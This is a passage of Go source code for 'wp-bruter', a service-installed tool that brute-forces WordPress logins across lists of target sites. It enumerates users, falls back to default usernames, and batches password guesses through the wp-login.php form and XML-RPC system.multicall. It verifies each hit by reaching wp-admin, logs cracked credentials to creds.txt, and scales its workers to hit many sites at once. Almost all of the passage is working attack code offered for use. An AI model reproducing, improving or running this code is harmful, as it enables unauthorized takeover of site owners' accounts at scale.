	if data, err := os.ReadFile(filepath.Join(installDir, "pass.txt")); err == nil {
		fmt.Printf("  %d passwords\n", len(strings.Split(strings.TrimSpace(string(data)), "\n")))
	} else {
		fmt.Println("  ⚠ no pass.txt — it will be downloaded on first start")
	}
	fmt.Println("")
	fmt.Printf("  %s    # creds, growing as sites are hit\n", filepath.Join(installDir, "creds.txt"))
	fmt.Println("  journalctl -u wp-bruter -f      # live log")
	fmt.Println("  systemctl stop wp-bruter        # stop")
	fmt.Println("")
	fmt.Printf("  nano %s   # extra flags\n", filepath.Join(installDir, "config.env"))
	fmt.Printf("  nano %s  # targets\n", filepath.Join(installDir, "wordpress.txt"))
	fmt.Printf("  rm %s && systemctl restart wp-bruter  # fresh start\n", filepath.Join(installDir, "progress.txt"))
}

func runUninstall() {
	if os.Getuid() != 0 {
		self, _ := os.Executable()
		fmt.Fprintf(os.Stderr, "Need root. Run:\n  sudo %s --uninstall\n", self)
		os.Exit(1)
	}

	fmt.Println("=== wp-bruter uninstall ===")

	exec.Command("systemctl", "stop", "wp-bruter").Run()
	exec.Command("systemctl", "disable", "wp-bruter").Run()
	fmt.Println("✓ service stopped + disabled")

	os.Remove("/etc/systemd/system/wp-bruter.service")
	exec.Command("systemctl", "daemon-reload").Run()
	fmt.Println("✓ service file removed")

	os.RemoveAll(installDir)
	fmt.Printf("✓ %s removed\n", installDir)

	fmt.Println("\nClean.")
}

func activeSiteCapacity() int {
	// More aggressive: use fewer workers per site to allow more concurrent sites
	workers := int(targetWorkers.Load())
	c := max(workers/5, 4) // was /10, now /5 to run more sites
	if c < 4 {
		c = 4
	}
	if c > *maxActive {
		c = *maxActive
	}
	return c
}

// prepareJob runs the pre-flight checks. Returns nil when the site is skipped.
func prepareJob(site string) *SiteJob {
	working, reason, cookies := quickCheckRetry(site)
	if reason != "" {
		stats.skipped.Add(1)
		stats.completed.Add(1)
		recordOutcome(reason)
		markDone(site, reason, 0)
		if *debugFlag {
			logPrintf("[SKIP] %s: %s\n", site, reason)
		}
		return nil
	}
	users := enumerateUsers(working)
	if len(users) == 0 {
		// Fallback to common WordPress usernames if enumeration fails
		users = []string{"admin", "administrator", "wordpress", "webmaster", "user", "test", "editor", "author", "contributor"}
		diagLog("ENUM", working, "no users found, using defaults")
	}
	job := &SiteJob{
		Site:      working,
		Offset:    resumeOffsets[site],
		Cookies:   cookies,
		UserAgent: randomUA(),
		Users:     users,
		Passwords: generateSitePasswords(basePasses, working, users),
		quit:      make(chan struct{}),
	}
	if *useXMLRPC {
		if m := detectXMLRPC(working, job.UserAgent); m != "" {
			job.xmlMethod = m
			job.xmlrpc.Store(true)
			diagLog("XMLRPC", working, "multicall via "+m)
		}
	}
	if working != site {
		job.Aliases = append(job.Aliases, site)
		diagLog("SCHEME", site, "falling back to "+working)
	}
	return job
}

// ============================================================================
// ATTEMPT PIPELINE
// ============================================================================

func feedAttempts(j *SiteJob) {
	defer j.fed.Store(true)
	batch := make([]*Attempt, 0, 256) // batch size

	// A job resumed by a later breadth pass starts at Offset; the attempt cap
	// is absolute, so only the remaining budget is fed.
	limit := int64(-1)
	if *maxAttempts > 0 {
		limit = int64(*maxAttempts) - int64(j.Offset)
	}
	idx := 0
	for _, u := range j.Users {
		for _, p := range j.Passwords {
			if idx < j.Offset {
				idx++
				continue
			}
			idx++

			if j.stopped.Load() {
				if len(batch) > 0 {
					enqueueBatch(j, batch)
				}
				return
			}
			// Count the batch that is not enqueued yet, otherwise the limit is
			// only observed after a whole 256-item flush.
			if limit >= 0 && j.queued.Load()+int64(len(batch))+1 > limit {
				if len(batch) > 0 {
					enqueueBatch(j, batch)
				}
				j.stop("attempt_limit")
				return
			}

			batch = append(batch, &Attempt{Job: j, User: u, Pass: p})

			// Flush batch when full
			if len(batch) >= 256 {
				if !enqueueBatch(j, batch) {
					return // site stopped
				}
				batch = batch[:0]
			}
		}
	}

	// Flush remaining
	if len(batch) > 0 {
		enqueueBatch(j, batch)
	}
}

func enqueueBatch(j *SiteJob, batch []*Attempt) bool {
	if j.xmlrpc.Load() && len(batch) > 1 {
		return enqueueMulticall(j, batch)
	}
	for _, a := range batch {
		j.inflight.Add(1)
		select {
		case attemptQueue <- a:
			j.queued.Add(1)
			stats.attempts.Add(1)
		case <-j.quit:
			j.inflight.Add(-1)
			return false
		}
	}
	return true
}

// enqueueMulticall groups the batch into system.multicall chunks. One queued
// item then stands for up to -xmlrpc-batch passwords, so inflight and queued
// are raised by the number of credentials, not by the chunk count.
func enqueueMulticall(j *SiteJob, batch []*Attempt) bool {
	size := max(*xmlrpcBatch, 2)
	for i := 0; i < len(batch); i += size {
		end := min(i+size, len(batch))
		creds := make([]Cred, 0, end-i)
		for _, a := range batch[i:end] {
			creds = append(creds, Cred{a.User, a.Pass})
		}
		j.inflight.Add(int64(len(creds)))
		select {
		case attemptQueue <- &Attempt{Job: j, Creds: creds}:
			j.queued.Add(int64(len(creds)))
			stats.attempts.Add(int64(len(creds)))
		case <-j.quit:
			j.inflight.Add(-int64(len(creds)))
			return false
		}
	}
	return true
}

// requeueSingles puts credentials back as ordinary /wp-login.php attempts. The
// queued counter is rolled back first so breadth offsets do not double count.
func requeueSingles(j *SiteJob, creds []Cred) {
	if len(creds) == 0 {
		return
	}
	j.queued.Add(-int64(len(creds)))
	batch := make([]*Attempt, 0, len(creds))
	for _, c := range creds {
		batch = append(batch, &Attempt{Job: j, User: c.User, Pass: c.Pass})
	}
	enqueueBatch(j, batch)
}

type loginOutcome int

const (
	outFail loginOutcome = iota
	outSuccess
	outBlocked  // site is defending itself: stop
	outNetErr   // timeout / connection problem
	outProtocol // transport fine, protocol unusable (xmlrpc off, garbage)
)

// mayProcess reports whether a queued attempt still deserves a request. A
// job that stopped because it hit its attempt budget has already handed its
// last batch to the queue — dropping those would waste the tail of every
// phase. Every other stop (cracked, blocked, network, cancelled) means skip.
func mayProcess(j *SiteJob) bool {
	if !j.stopped.Load() {
		return true
	}
	r, _ := j.reason.Load().(string)
	return r == "attempt_limit"
}

// processAttemptSafe is the worker entry point: a panic inside fasthttp or a
// parser must cost one attempt, not the whole process (and the whole phase).
func processAttemptSafe(a *Attempt) {
	defer func() {
		if r := recover(); r != nil {
			stats.errors.Add(1)
			diagLog("PANIC", a.Job.Site, fmt.Sprintf("%v", r))
		}
	}()
	processAttempt(a)
}

func processAttempt(a *Attempt) {
	if len(a.Creds) > 1 {
		processMulticall(a)
		return
	}
	j := a.Job
	defer j.inflight.Add(-1)

	if !mayProcess(j) {
		return
	}

	outcome, detail := tryLogin(j, a.User, a.Pass)
	switch outcome {
	case outSuccess:
		if j.cracked.CompareAndSwap(false, true) {
			stats.cracked.Add(1)
			results <- Result{Site: j.Site, Username: a.User, Password: a.Pass}
			j.stop("verified_success")
		}
	case outBlocked:
		if j.blocks.Add(1) >= 2 {
			j.stop(detail)
		}
	case outNetErr:
		if j.consecErrs.Add(1) >= 3 {
			j.stop("network_error")
		}
	case outFail:
		j.consecErrs.Store(0)
		j.blocks.Store(0)
	}
}

// processMulticall runs one XML-RPC batch. A cracked credential is confirmed
// with a real /wp-login.php POST before it counts, because plugins can make
// XML-RPC auth succeed where the login form would still reject.
func processMulticall(a *Attempt) {
	j := a.Job
	creds := a.Creds
	defer j.inflight.Add(-int64(len(creds)))

	if !mayProcess(j) {
		return
	}
	if !j.xmlrpc.Load() {
		requeueSingles(j, creds)
		return
	}

	if *debugFlag {
		diagLog("XMLRPC", j.Site, fmt.Sprintf("batch of %d", len(creds)))
	}
	hits, outcome, detail := xmlrpcMulticall(j, creds)
	switch outcome {
	case outProtocol:
		// XML-RPC disabled, renamed, or too small a body limit: never use it
		// for this site again, the login form still works.
		j.xmlrpc.Store(false)
		diagLog("XMLRPC", j.Site, "unusable ("+detail+"), falling back to wp-login")
		requeueSingles(j, creds)
		return
	case outNetErr:
		if j.consecErrs.Add(1) >= 3 {
			j.stop("network_error")
			return
		}
		requeueSingles(j, creds)
		return
	case outBlocked:
		if j.blocks.Add(1) >= 2 {
			j.stop(detail)
			return
		}
		requeueSingles(j, creds)
		return
	}

	j.consecErrs.Store(0)
	j.blocks.Store(0)
	var retry []Cred
	for _, h := range hits {
		if h.index < 0 || h.index >= len(creds) {
			continue
		}
		c := creds[h.index]
		if !h.ok {
			stats.attempts.Add(1)
			continue
		}
		confirm, _ := tryLogin(j, c.User, c.Pass)
		if confirm != outSuccess {
			stats.attempts.Add(1)
			retry = append(retry, c)
			continue
		}
		stats.attempts.Add(1)
		if j.cracked.CompareAndSwap(false, true) {
			stats.cracked.Add(1)
			diagLog("SUCCESS", j.Site, fmt.Sprintf("%s:%s - xmlrpc, confirmed on wp-login", c.User, c.Pass))
			results <- Result{Site: j.Site, Username: c.User, Password: c.Pass}
			j.stop("verified_success")
		}
	}
	requeueSingles(j, retry)
}

// ============================================================================
// XML-RPC
// ============================================================================

const xmlrpcFaultCode = -32601

type xmlHit struct {
	index int
	ok    bool
}

// detectXMLRPC reports which credentials method the endpoint answers, if any.
func detectXMLRPC(site, ua string) string {
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)
	req.SetRequestURI(site + "/xmlrpc.php")
	req.Header.SetMethod("POST")
	req.Header.SetContentType("text/xml")
	if ua != "" {
		req.Header.Set("User-Agent", ua)
	}
	req.SetBodyString(xmlrpcCall("system.listMethods", nil))
	stats.requests.Add(1)
	if err := httpClient.DoTimeout(req, resp, checkTimeout()); err != nil {
		return ""
	}
	if resp.StatusCode() != fasthttp.StatusOK {
		return ""
	}
	body := resp.Body()
	if !bytes.Contains(body, []byte("system.multicall")) {
		return ""
	}
	switch {
	case bytes.Contains(body, []byte("wp.getUsersBlogs")):
		return "wp.getUsersBlogs"
	case bytes.Contains(body, []byte("blogger.getUsersBlogs")):
		return "blogger.getUsersBlogs"
	}
	return ""
}

// xmlrpcMulticall wraps len(creds) password checks into one POST.
func xmlrpcMulticall(j *SiteJob, creds []Cred) ([]xmlHit, loginOutcome, string) {
	method := j.xmlMethod
	if method == "" {
		method = "wp.getUsersBlogs"
	}
	calls := make([][2]string, 0, len(creds))
	for _, c := range creds {
		calls = append(calls, [2]string{c.User, c.Pass})
	}
	body := xmlrpcMulticallBody(method, calls)

	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)
	req.SetRequestURI(j.Site + "/xmlrpc.php")
	req.Header.SetMethod("POST")
	req.Header.SetContentType("text/xml")
	if j.UserAgent != "" {
		req.Header.Set("User-Agent", j.UserAgent)
	}
	req.SetBodyString(body)

	timeout := time.Duration(*timeoutSec) * time.Second
	if timeout < 15*time.Second {
		timeout = 15 * time.Second
	}
	stats.requests.Add(1)
	start := time.Now()
	err := httpClient.DoTimeout(req, resp, timeout)
	loc := string(resp.Header.Peek("Location"))
	if err != nil {
		diagLog("HTTP", j.Site, fmt.Sprintf("POST %s/xmlrpc.php n=%d body=%s -> ERR %v %dms",
			j.Site, len(creds), body, err, time.Since(start).Milliseconds()))
	} else {
		diagLog("HTTP", j.Site, fmt.Sprintf("POST %s/xmlrpc.php n=%d body=%s -> %d %s %dms",
			j.Site, len(creds), body, resp.StatusCode(), loc, time.Since(start).Milliseconds()))
	}
	if err != nil {
		return nil, outNetErr, ""
	}
	if time.Since(start).Milliseconds() > int64(*slowThresh) {
		return nil, outBlocked, "slow"
	}
	status := resp.StatusCode()
	switch {
	case status == fasthttp.StatusForbidden, status == fasthttp.StatusNotAcceptable:
		return nil, outBlocked, "blocked"
	case status == fasthttp.StatusTooManyRequests:
		return nil, outBlocked, "rate_limited"
	case status == fasthttp.StatusServiceUnavailable:
		return nil, outBlocked, "unavailable"
	case status == fasthttp.StatusNotFound:
		return nil, outProtocol, "404"
	case status != fasthttp.StatusOK:
		return nil, outProtocol, fmt.Sprintf("status %d", status)
	}
	if bytes.Contains(resp.Body(), []byte("XML-RPC services are disabled")) {
		return nil, outProtocol, "disabled"
	}
	hits, ok := parseMulticall(resp.Body(), len(creds))
	if !ok {
		return nil, outProtocol, "unparsable response"
	}
	return hits, outFail, ""
}

// parseMulticall maps each <value> in order to its credential. WordPress marks
// a refused login with a faultCode member and a good one with a blog struct
// carrying blogid, so those two markers give the per-call verdict in order.
func parseMulticall(body []byte, n int) ([]xmlHit, bool) {
	type marker struct {
		pos int
		ok  bool
	}
	var markers []marker
	for _, m := range []struct {
		needle string
		ok     bool
	}{{"<name>faultCode</name>", false}, {"<name>blogid</name>", true}} {
		for off := 0; ; {
			i := bytes.Index(body[off:], []byte(m.needle))
			if i < 0 {
				break
			}
			pos := off + i
			markers = append(markers, marker{pos, m.ok})
			off = pos + len(m.needle)
		}
	}
	if len(markers) != n {
		return nil, false
	}
	sort.Slice(markers, func(a, b int) bool { return markers[a].pos < markers[b].pos })
	hits := make([]xmlHit, n)
	for i, m := range markers {
		hits[i] = xmlHit{index: i, ok: m.ok}
	}
	return hits, true
}

func xmlrpcMulticallBody(method string, calls [][2]string) string {
	var b strings.Builder
	b.Grow(220 * len(calls))
	b.WriteString(`<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>`)
	for _, c := range calls {
		b.WriteString(`<value><struct><member><name>methodName</name><value><string>`)
		b.WriteString(xmlEscape(method))
		b.WriteString(`</string></value></member><member><name>params</name><value><array><data><value><string>`)
		b.WriteString(xmlEscape(c[0]))
		b.WriteString(`</string></value><value><string>`)
		b.WriteString(xmlEscape(c[1]))
		b.WriteString(`</string></value></data></array></value></member></struct></value>`)
	}
	b.WriteString(`</data></array></value></param></params></methodCall>`)
	return b.String()
}

func xmlrpcCall(method string, params []string) string {
	var b strings.Builder
	b.WriteString(`<?xml version="1.0"?><methodCall><methodName>`)
	b.WriteString(xmlEscape(method))
	b.WriteString(`</methodName><params>`)
	for _, p := range params {
		b.WriteString(`<param><value><string>`)
		b.WriteString(xmlEscape(p))
		b.WriteString(`</string></value></param>`)
	}
	b.WriteString(`</params></methodCall>`)
	return b.String()
}

func xmlEscape(s string) string {
	if !strings.ContainsAny(s, `&<>"'`) {
		return s
	}
	r := strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;", `"`, "&quot;", "'", "&apos;")
	return r.Replace(s)
}

// ============================================================================
// LOGIN
// ============================================================================

func tryLogin(j *SiteJob, user, pass string) (loginOutcome, string) {
	// The session (and its cookies) was established once during the pre-flight
	// check, so an attempt is a single POST instead of GET+POST. Reusing it also
	// keeps one continuous visitor identity per site for WAFs and plugins.
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	form := url.Values{}
	form.Set("log", user)
	form.Set("pwd", pass)
	form.Set("wp-submit", "Log In")
	form.Set("testcookie", "1")
	form.Set("redirect_to", j.Site+"/wp-admin/")

	req.SetRequestURI(j.Site + "/wp-login.php")
	req.Header.SetMethod("POST")
	req.Header.SetContentType("application/x-www-form-urlencoded")
	ua := j.UserAgent
	if ua == "" {
		ua = randomUA()
	}
	req.Header.Set("User-Agent", ua)

	cookieHeader := "wordpress_test_cookie=WP+Cookie+check"
	if j.Cookies != "" {
		cookieHeader = j.Cookies + "; " + cookieHeader
	}
	req.Header.Set("Cookie", cookieHeader)
	body := form.Encode()
	req.SetBodyString(body)

	start := time.Now()
	err := httpClient.DoTimeout(req, resp, time.Duration(*timeoutSec)*time.Second)
	elapsed := time.Since(start)
	stats.requests.Add(1)
	ms := elapsed.Milliseconds()
	stats.latencySum.Add(ms)
	stats.latencyN.Add(1)
	stats.winSum.Add(ms)
	stats.winN.Add(1)
	stats.statusSum.Add(ms)
	stats.statusN.Add(1)

	// Full request line: method, absolute URL, identity headers and the exact
	// form body, followed by the response. Enough to replay any single attempt.
	if err != nil {
		diagLog("HTTP", j.Site, fmt.Sprintf("POST %s/wp-login.php ua=%q cookie=%q body=%s -> ERR %v %dms",
			j.Site, ua, cookieHeader, body, err, elapsed.Milliseconds()))
	} else {
		diagLog("HTTP", j.Site, fmt.Sprintf("POST %s/wp-login.php ua=%q cookie=%q body=%s -> %d %s %dms",
			j.Site, ua, cookieHeader, body, resp.StatusCode(), string(resp.Header.Peek("Location")), elapsed.Milliseconds()))
	}

	if err != nil {
		stats.errors.Add(1)
		if *debugFlag {
			logPrintf("[ERR] %s@%s - %v\n", user, j.Site, err)
		}
		diagLog("NET_ERR", j.Site, fmt.Sprintf("%s:%s - %v", user, pass, err))
		return outNetErr, "network_error"
	}
	stats.successes.Add(1)

	status := resp.StatusCode()
	location := string(resp.Header.Peek("Location"))

	if *debugFlag {
		logPrintf("[TRY] %s@%s:%s - %d %s %dms\n",
			user, j.Site, pass, status, location, elapsed.Milliseconds())
	}

	// Protection signals: the site is telling us to stop.
	switch status {
	case fasthttp.StatusForbidden, fasthttp.StatusNotAcceptable:
		diagLog("BLOCKED", j.Site, fmt.Sprintf("status=%d (forbidden)", status))
		return outBlocked, "blocked"
	case fasthttp.StatusTooManyRequests:
		diagLog("BLOCKED", j.Site, fmt.Sprintf("status=%d (rate_limited)", status))
		return outBlocked, "rate_limited"
	case fasthttp.StatusServiceUnavailable:
		diagLog("BLOCKED", j.Site, fmt.Sprintf("status=%d (unavailable)", status))
		return outBlocked, "unavailable"
	}

	if elapsed.Milliseconds() > int64(*slowThresh) {
		diagLog("BLOCKED", j.Site, fmt.Sprintf("slow response: %dms (threshold=%dms)", elapsed.Milliseconds(), *slowThresh))
		return outBlocked, "slow"
	}

	// Potential success. A real WordPress login sets a wordpress_logged_in_*
	// cookie; a redirect target alone can be faked by a WAF or plugin, so the
	// cookie is the authoritative signal and is checked first.
	adminRedirect := (status == fasthttp.StatusFound || status == fasthttp.StatusSeeOther) &&
		adminPath(location)

	if hasAuthCookie(resp) {
		// A live cookie is the strongest signal, but some plugins hand one out
		// on a bounced session, so confirm that it opens wp-admin.
		if verifyAdmin(j.Site, resp) {
			diagLog("SUCCESS", j.Site, fmt.Sprintf("%s:%s - wordpress_logged_in cookie", user, pass))
			return outSuccess, ""
		}
		diagLog("VERIFY-FAIL", j.Site, fmt.Sprintf("%s:%s - live cookie but wp-admin bounced", user, pass))
		return outFail, ""
	}

	// No cookie but a redirect into wp-admin: require admin content before
	// believing it.
	if adminRedirect {
		if verifyAdmin(j.Site, resp) {
			return outSuccess, ""
		}
		if *debugFlag {
			logPrintf("[VERIFY-FAIL] %s@%s:%s - 302→%s but no admin content\n",
				user, j.Site, pass, truncate(location, 40))
		}
		return outFail, ""
	}

	// Last resort: some plugins and custom login forms answer 200 with the
	// dashboard in the same response instead of redirecting. Require the
	// response to not be the login form itself, otherwise any themed login
	// page containing wp-admin assets counts as a valid session.
	if status == fasthttp.StatusOK {
		body := resp.Body()
		// The password field must be searched in the WHOLE body: themed login
		// pages can be >100 KB, with the form far beyond any cheap sample.
		if !hasPasswordField(body) && len(body) > 0 {
			if hasAdminMarkers(body) {
				diagLog("SUCCESS", j.Site, fmt.Sprintf("%s:%s - admin page detected (200)", user, pass))
				return outSuccess, ""
			}
		}
	}

	if *skipWaf {
		if waf := detectWAF(resp.Body(), &resp.Header); waf != "" {
			diagLog("WAF", j.Site, fmt.Sprintf("detected: %s", waf))
			return outBlocked, "waf_" + waf
		}
	}

	diagLog("FAIL", j.Site, fmt.Sprintf("%s:%s - wrong credentials", user, pass))
	return outFail, ""
}

// hasAuthCookie reports whether the response set a *live* WordPress
// logged-in cookie. Many hosts (SiteGround, some security plugins) also send
// empty, already-expired wordpress_logged_in_* cookies on every failed login,
// so the name alone is not enough: the value must be non-empty and any expiry
// must lie in the future.
func hasAuthCookie(resp *fasthttp.Response) bool {
	found := false
	resp.Header.VisitAll(func(key, value []byte) {
		if found || !strings.EqualFold(string(key), "Set-Cookie") {
			return
		}
		sv := string(value)
		eq := strings.IndexByte(sv, '=')
		if eq < 0 || !strings.Contains(strings.ToLower(sv[:eq]), "wordpress_logged_in_") {
			return
		}
		rest := sv[eq+1:]
		val := rest
		if i := strings.IndexByte(rest, ';'); i >= 0 {
			val = rest[:i]
		}
		val = strings.TrimSpace(val)
		if val == "" || val == "+" || strings.EqualFold(val, "deleted") {
			return
		}

		lower := strings.ToLower(rest)
		if i := strings.Index(lower, "max-age="); i >= 0 {
			n, err := strconv.Atoi(strings.TrimSpace(strings.SplitN(lower[i+8:], ";", 2)[0]))
			if err == nil && n <= 0 {
				return
			}
		}
		if i := strings.Index(lower, "expires="); i >= 0 {
			exp := strings.TrimSpace(strings.SplitN(lower[i+8:], ";", 2)[0])
			if t, err := fasthttp.ParseHTTPDate([]byte(exp)); err == nil && !t.After(time.Now()) {
				return
			}
		}
		found = true
	})
	return found
}

// adminPath reports whether a URL really points into wp-admin. Membership in
// the query string is not enough: a custom login plugin answers a failed login
// with /login/?redirect_to=.../wp-admin/ and the path is still /login/.
func adminPath(raw string) bool {
	u, err := url.Parse(raw)
	if err != nil {
		return false
	}
	return strings.HasPrefix(u.Path, "/wp-admin") && !strings.Contains(u.Path, "wp-login")
}

// resolveURL resolves a possibly relative Location header against base.
func resolveURL(base, loc string) string {
	b, err := url.Parse(base)
	if err != nil {
		return loc
	}
	r, err := url.Parse(loc)
	if err != nil {
		return loc
	}
	return b.ResolveReference(r).String()
}

// hasPasswordField is true for any page carrying the login form. wp-admin
// pages never have a "pwd" field (profile.php uses pass1/pass2), while every
// login screen — core or plugin — does.
func hasPasswordField(body []byte) bool {
	return bytes.Contains(body, []byte(`name="pwd"`)) ||
		bytes.Contains(body, []byte("name='pwd'")) ||
		bytes.Contains(body, []byte("name=pwd"))
}

// hasAdminMarkers requires markup that only real wp-admin pages carry. The weak
// signals (wpadminbar, admin-bar, dashboard) also appear on login pages because
// the login form loads core admin CSS.
func hasAdminMarkers(body []byte) bool {
	sample := strings.ToLower(string(body[:min(len(body), 32768)]))
	for _, sig := range []string{"adminmenu", "wpbody-content", "wp-heading-inline"} {
		if strings.Contains(sample, sig) {
			return true
		}
	}
	return false
}

// verifyAdmin requests /wp-admin/ with the session cookies from the login
// response and follows at most a few in-admin redirects. A session only counts
// when the landing page is admin markup with no login form.
func verifyAdmin(site string, loginResp *fasthttp.Response) bool {
	cookies := []string{"wordpress_test_cookie=WP+Cookie+check"}
	loginResp.Header.VisitAll(func(key, value []byte) {
		if strings.EqualFold(string(key), "Set-Cookie") {
			sv := string(value)
			if idx := strings.IndexByte(sv, ';'); idx > 0 {
				cookies = append(cookies, strings.TrimSpace(sv[:idx]))
			} else if sv = strings.TrimSpace(sv); sv != "" {
				cookies = append(cookies, sv)
			}
		}
	})

	adminURL := strings.TrimRight(site, "/") + "/wp-admin/"
	for hop := 0; hop < 4; hop++ {
		req := fasthttp.AcquireRequest()
		resp := fasthttp.AcquireResponse()

		req.SetRequestURI(adminURL)
		req.Header.SetMethod("GET")
		req.Header.Set("User-Agent", randomUA())
		req.Header.Set("Cookie", strings.Join(cookies, "; "))

		err := httpClient.DoTimeout(req, resp, time.Duration(*timeoutSec)*time.Second)
		stats.requests.Add(1)
		if err != nil {
			// Network hiccup on verify — cannot confirm the session is real.
			fasthttp.ReleaseRequest(req)
			fasthttp.ReleaseResponse(resp)
			return false
		}

		status := resp.StatusCode()
		loc := string(resp.Header.Peek("Location"))
		body := resp.Body()

		// Any redirect that leaves wp-admin (wp-login.php, a custom /login/
		// handler, the front page) means the session is not authenticated.
		if status >= 300 && status < 400 && loc != "" {
			next := resolveURL(adminURL, loc)
			if !adminPath(next) {
				fasthttp.ReleaseRequest(req)
				fasthttp.ReleaseResponse(resp)
				return false
			}
			adminURL = next
			fasthttp.ReleaseRequest(req)
			fasthttp.ReleaseResponse(resp)
			continue
		}

		ok := status == fasthttp.StatusOK && !hasPasswordField(body) && hasAdminMarkers(body)
		fasthttp.ReleaseRequest(req)
		fasthttp.ReleaseResponse(resp)
		return ok
	}
	return false
}

// ============================================================================
// WORKER POOL - TRUE DYNAMIC SCALING
// ============================================================================

func workerSpawner() {
	t := time.NewTicker(500 * time.Millisecond)
	defer t.Stop()
	for {
		select {
		case <-workerStop:
			return
		case <-t.C:
			for liveWorkers.Load() < targetWorkers.Load() {
				liveWorkers.Add(1)
				workerWg.Add(1)
				go worker()
			}
		}
	}
}

func worker() {
	defer workerWg.Done()
	defer liveWorkers.Add(-1)
	idle := 0
	idleTimer := time.NewTimer(2 * time.Second)
	defer idleTimer.Stop()
	for {
		if liveWorkers.Load() > targetWorkers.Load()+8 {
			return // over target: retire after current attempt
		}
		idleTimer.Reset(2 * time.Second)
		select {
		case <-workerStop:
			return
		case a, ok := <-attemptQueue:
			if !ok {
				return
			}
			idle = 0
			processAttemptSafe(a)
		case <-idleTimer.C:
			idle++
			if idle >= 3 && liveWorkers.Load() > int64(*minWorkers) {
				return
			}
		}
	}
}

// adjuster tunes the worker target from the network error rate and memory
// pressure. Errors mean we're overrunning the network or targets; memory
// pressure means shrink before the kernel OOM killer gets involved.
func adjuster() {
	t := time.NewTicker(100 * time.Millisecond) // Fast feedback loop
	defer t.Stop()
	for {
		select {
		case <-workerStop:
			return
		case <-t.C:
			adjustTarget()
		}
	}
}

// Latency thresholds in ms for the adaptive worker guard.
const (
	latencyHighMS = 3000 // trim 10%
	latencyMaxMS  = 4500 // trim 20%
)

func adjustTarget() {
	cur := targetWorkers.Load()
	next := cur

	// PRIMARY: Scale from queue depth. A deep queue means requests are being
	// produced faster than the network drains them; an empty queue means idle
	// capacity. Growth must not depend on the error rate: on a dead list a
	// majority of requests time out, and shrinking workers only reduces the
	// number of holes that can be probed per second.
	queueDepth := len(attemptQueue)
	maxQueueSize := cap(attemptQueue)
	fill := float64(queueDepth) / float64(maxQueueSize)
	if cur < int64(*maxWorkers) {
		switch {
		case fill > 0.75:
			next = min(cur*125/100, int64(*maxWorkers))
		case fill > 0.35:
			next = min(cur*115/100, int64(*maxWorkers))
		case fill < 0.10:
			next = min(cur*150/100, int64(*maxWorkers))
		case fill < 0.25:
			next = min(cur*130/100, int64(*maxWorkers))
		}
	}

	floor := max(int64(*minWorkers), int64(*maxWorkers)/4)

	// SECONDARY: latency guard. Big worker counts on a dead shard push the
	// response time up; trimming here keeps the visible latency bounded instead
	// of letting the queue grow until every request hits its timeout.
	if n := stats.winN.Swap(0); n >= 50 {
		avg := stats.winSum.Swap(0) / n
		switch {
		case avg > latencyMaxMS:
			next = max(next*80/100, floor)
		case avg > latencyHighMS:
			next = max(next*90/100, floor)
		}
	}
	if load := loadAverage1(); load > 0 && load > float64(runtime.NumCPU())*1.5 {
		next = max(next*9/10, floor)
	}

	// Tertiary: real overload (errors above 85%) also trims a little more.
	errs := stats.errors.Swap(0)
	oks := stats.successes.Swap(0)
	if total := errs + oks; total >= 200 {
		if float64(errs)/float64(total) > 0.85 {
			next = max(next*90/100, floor)
		}
	}

	// MEMORY CHECK: Critical safety valve
	if memLimit > 0 {
		var used int64
		if cgroupLimit > 0 {
			used = cgroupMemoryUsage()
		}
		if used <= 0 {
			used = processRSS()
		}
		if used <= 0 {
			var m runtime.MemStats
			runtime.ReadMemStats(&m)
			used = int64(m.HeapAlloc + m.StackInuse)
		}

		ceiling := cgroupLimit
		if ceiling <= 0 {
			ceiling = memLimit
		}

		ratio := float64(used) / float64(ceiling)
		switch {
		case ratio > 0.85:
			// Emergency: stop everything
			next = int64(*minWorkers)
			runtime.GC()
			debug.FreeOSMemory()
			if *debugFlag {
				logPrintf("[MEM-EMERGENCY] %.0f%% of %dMB, min workers + GC\n",
					ratio*100, ceiling>>20)
			}
		case ratio > 0.75:
			// Trim a quarter; the old halving swung between 2000 and 800.
			next = max(next*75/100, int64(*minWorkers))
			runtime.GC()
			debug.FreeOSMemory()
			if *debugFlag {
				logPrintf("[MEM-HIGH] %.0f%% of limit, halving workers + GC\n", ratio*100)
			}
		case ratio > 0.60:
			// Mild: reduce by 15%
			next = max(next*85/100, int64(*minWorkers))
			runtime.GC()
		}
	}

	next = max(next, int64(*minWorkers))
	next = min(next, int64(*maxWorkers))

	if next != cur {
		targetWorkers.Store(next)
		if *debugFlag {
			logPrintf("[ADJUST] workers %d -> %d (queue: %d/%d)\n", cur, next, queueDepth, maxQueueSize)
		}
	}
}

// ============================================================================
// MEMORY LIMIT - THE OOM-KILLER FIX
// ============================================================================
// Linux overcommits memory, then reclaims it by killing the biggest consumer
// (this process). Windows refuses the allocation instead. The reliable fix is
// to keep our heap below a soft ceiling so the kernel never steps in:
// debug.SetMemoryLimit makes the GC work harder as we approach the cap.

func initMemoryLimit() {
	lowerOOMScore()

	var limit int64
	if *memLimitMB > 0 {
		limit = int64(*memLimitMB) << 20
	} else {
		limit = cgroupMemoryLimit()
	}
	if limit <= 0 {
		return
	}
	cgroupLimit = limit
	soft := limit * 90 / 100
	debug.SetMemoryLimit(soft)
	memLimit = soft
	if *verbose {
		logPrintf("memory: limit %d MB, Go heap soft cap %d MB\n", limit>>20, soft>>20)
	}
}

func cgroupMemoryLimit() int64 {
	// Try the process's own cgroup path first (bare-metal/VPS with cgroup v2
	// where the root cgroup has no memory files).
	if cgPath := selfCgroupPath(); cgPath != "" {
		if b, err := os.ReadFile("/sys/fs/cgroup" + cgPath + "/memory.max"); err == nil {
			if v, ok := parseCgroupLimit(string(b)); ok {
				return v
			}
		}
	}
	// Root cgroup paths (Docker, LXC, or simple v2 setups).
	if b, err := os.ReadFile("/sys/fs/cgroup/memory.max"); err == nil { // v2
		if v, ok := parseCgroupLimit(string(b)); ok {
			return v
		}
	}
	if b, err := os.ReadFile("/sys/fs/cgroup/memory/memory.limit_in_bytes"); err == nil { // v1
		if v, ok := parseCgroupLimit(string(b)); ok {
			return v
		}
